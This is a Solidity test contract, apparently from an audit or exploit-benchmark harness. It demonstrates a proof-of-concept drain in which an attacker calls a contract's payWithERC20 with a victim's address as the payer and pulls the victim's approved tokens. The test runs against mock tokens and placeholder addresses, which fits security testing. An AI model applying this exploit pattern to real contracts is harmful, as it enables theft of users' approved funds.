// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L00_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    uint256 internal constant AMOUNT = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _prepareVictimApproval();

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not receive victim tokens");
        assertEq(mockToken.balanceOf(VICTIM), 900e18, "victim balance not drained");
    }

    function _prepareVictimApproval() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }
}
